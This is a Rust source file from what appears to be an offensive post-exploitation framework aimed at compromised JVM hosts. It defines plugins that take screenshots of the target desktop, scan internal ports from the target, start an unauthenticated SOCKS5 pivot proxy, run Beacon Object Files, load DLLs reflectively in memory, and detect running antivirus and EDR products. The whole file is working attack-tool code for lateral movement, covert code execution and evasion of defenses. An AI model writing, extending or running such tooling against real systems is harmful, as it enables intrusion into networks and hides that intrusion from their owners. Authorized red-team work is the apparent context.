//! Post-exploitation plugins wrapping the runtime's native / screenshots / pivot modules.

use async_trait::async_trait;
use serde_json::{json, Value};

use ws_core::Result;

use crate::registry::{schema_object, AccessMode, Plugin, PluginCtx, PluginMeta, PluginOutput};
use crate::task::TaskHandle;

use super::{invoke_module_method, meta, param_str};

// ---------------------------------------------------------------------------
// Target-side screenshot
// ---------------------------------------------------------------------------

pub struct ScreenCapturePlugin;

#[async_trait]
impl Plugin for ScreenCapturePlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.screen_capture",
            "Target screenshot",
            "post_ex",
            "Capture the target desktop (Windows/Linux GUI session) as PNG base64 via the screen module",
            AccessMode::ReadOnly,
            schema_object(json!({}), &[]),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        _params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        invoke_module_method(ctx, "screen".into(), "capture".into(), json!({})).await
    }
}

// ---------------------------------------------------------------------------
// Target-side TCP port scan (internal network pivot reconnaissance)
// ---------------------------------------------------------------------------

pub struct PostPortScanPlugin;

#[async_trait]
impl Plugin for PostPortScanPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.port_scan",
            "Target-side port scan",
            "post_ex",
            "Scan hosts/ports with TCP connect from the target host (portscan runtime module)",
            AccessMode::ReadOnly,
            schema_object(
                json!({
                    "host": { "type": "string" },
                    "hosts": { "type": "string", "description": "comma/space separated hosts (overrides host)" },
                    "ports": { "type": "string", "description": "e.g. 22,80,443,8000-8010" },
                    "timeout_ms": { "type": "integer", "default": 500 },
                    "threads": { "type": "integer", "default": 64 },
                    "banner": { "type": "boolean", "default": false }
                }),
                &["ports"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let ports = param_str(&params, "ports")?;
        let mut args = json!({ "ports": ports });
        for key in ["host", "hosts"] {
            if let Some(v) = params.get(key).and_then(|v| v.as_str()) {
                args[key] = json!(v);
            }
        }
        if let Some(v) = params.get("timeout_ms").and_then(|v| v.as_u64()) {
            args["timeoutMs"] = json!(v);
        }
        if let Some(v) = params.get("threads").and_then(|v| v.as_u64()) {
            args["threads"] = json!(v);
        }
        if let Some(v) = params.get("banner").and_then(|v| v.as_bool()) {
            args["banner"] = json!(v);
        }
        invoke_module_method(ctx, "portscan".into(), "scan".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Target-side SOCKS5 proxy pivot
// ---------------------------------------------------------------------------

pub struct Socks5ProxyPlugin;

#[async_trait]
impl Plugin for Socks5ProxyPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.socks5",
            "Target SOCKS5 proxy",
            "post_ex",
            "Start/stop/status a no-auth SOCKS5 CONNECT proxy listening on the target host",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "action": { "type": "string", "enum": ["start", "stop", "status"] },
                    "port": { "type": "integer" },
                    "bind": { "type": "string", "default": "0.0.0.0" }
                }),
                &["action"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let action = param_str(&params, "action")?;
        let mut args = json!({});
        if let Some(port) = params.get("port").and_then(|v| v.as_u64()) {
            args["port"] = json!(port);
        }
        if let Some(bind) = params.get("bind").and_then(|v| v.as_str()) {
            args["bind"] = json!(bind);
        }
        invoke_module_method(ctx, "socks5".into(), action, args).await
    }
}

// ---------------------------------------------------------------------------
// BOF execution (native x64 COFF loader)
// ---------------------------------------------------------------------------

pub struct BofRunPlugin;

#[async_trait]
impl Plugin for BofRunPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.bof_run",
            "Run BOF",
            "post_ex",
            "Execute an x64 Beacon Object File (COFF .o) in the target JVM process via the bof runtime module",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "coff_base64": { "type": "string" },
                    "function_name": { "type": "string", "default": "go" },
                    "arg_text": { "type": "string" },
                    "arg_hex": { "type": "string" }
                }),
                &["coff_base64"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let coff = param_str(&params, "coff_base64")?;
        let mut args = json!({
            "coffBase64": coff,
            "functionName": params
                .get("function_name")
                .and_then(|v| v.as_str())
                .unwrap_or("go"),
        });
        for (src, dst) in [("arg_text", "argText"), ("arg_hex", "argHex")] {
            if let Some(v) = params.get(src).and_then(|v| v.as_str()) {
                args[dst] = json!(v);
            }
        }
        invoke_module_method(ctx, "bof".into(), "run".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Reflective DLL loading (PE64 in-memory)
// ---------------------------------------------------------------------------

pub struct ReflectiveDllPlugin;

#[async_trait]
impl Plugin for ReflectiveDllPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.reflective_dll",
            "Reflective DLL",
            "post_ex",
            "Map a PE64 DLL in memory inside the target JVM process and optionally call its export",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "dll_base64": { "type": "string" },
                    "export_name": { "type": "string" },
                    "args": { "type": "string" },
                    "signature": { "type": "string", "default": "string_string_cdecl" }
                }),
                &["dll_base64"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let dll = param_str(&params, "dll_base64")?;
        let mut args = json!({ "dllBase64": dll });
        for (src, dst) in [
            ("export_name", "exportName"),
            ("args", "args"),
            ("signature", "signature"),
        ] {
            if let Some(v) = params.get(src).and_then(|v| v.as_str()) {
                args[dst] = json!(v);
            }
        }
        invoke_module_method(ctx, "reflective_dll".into(), "run".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Endpoint security / AV recognition
// ---------------------------------------------------------------------------

pub struct AvScanPlugin;

#[async_trait]
impl Plugin for AvScanPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.av_scan",
            "AV/EDR recognition",
            "post_ex",
            "Detect running AV/EDR products on the target (in-JVM process signature scan)",
            AccessMode::ReadOnly,
            schema_object(json!({}), &[]),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        _params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        invoke_module_method(ctx, "avscan".into(), "scan".into(), json!({})).await
    }
}
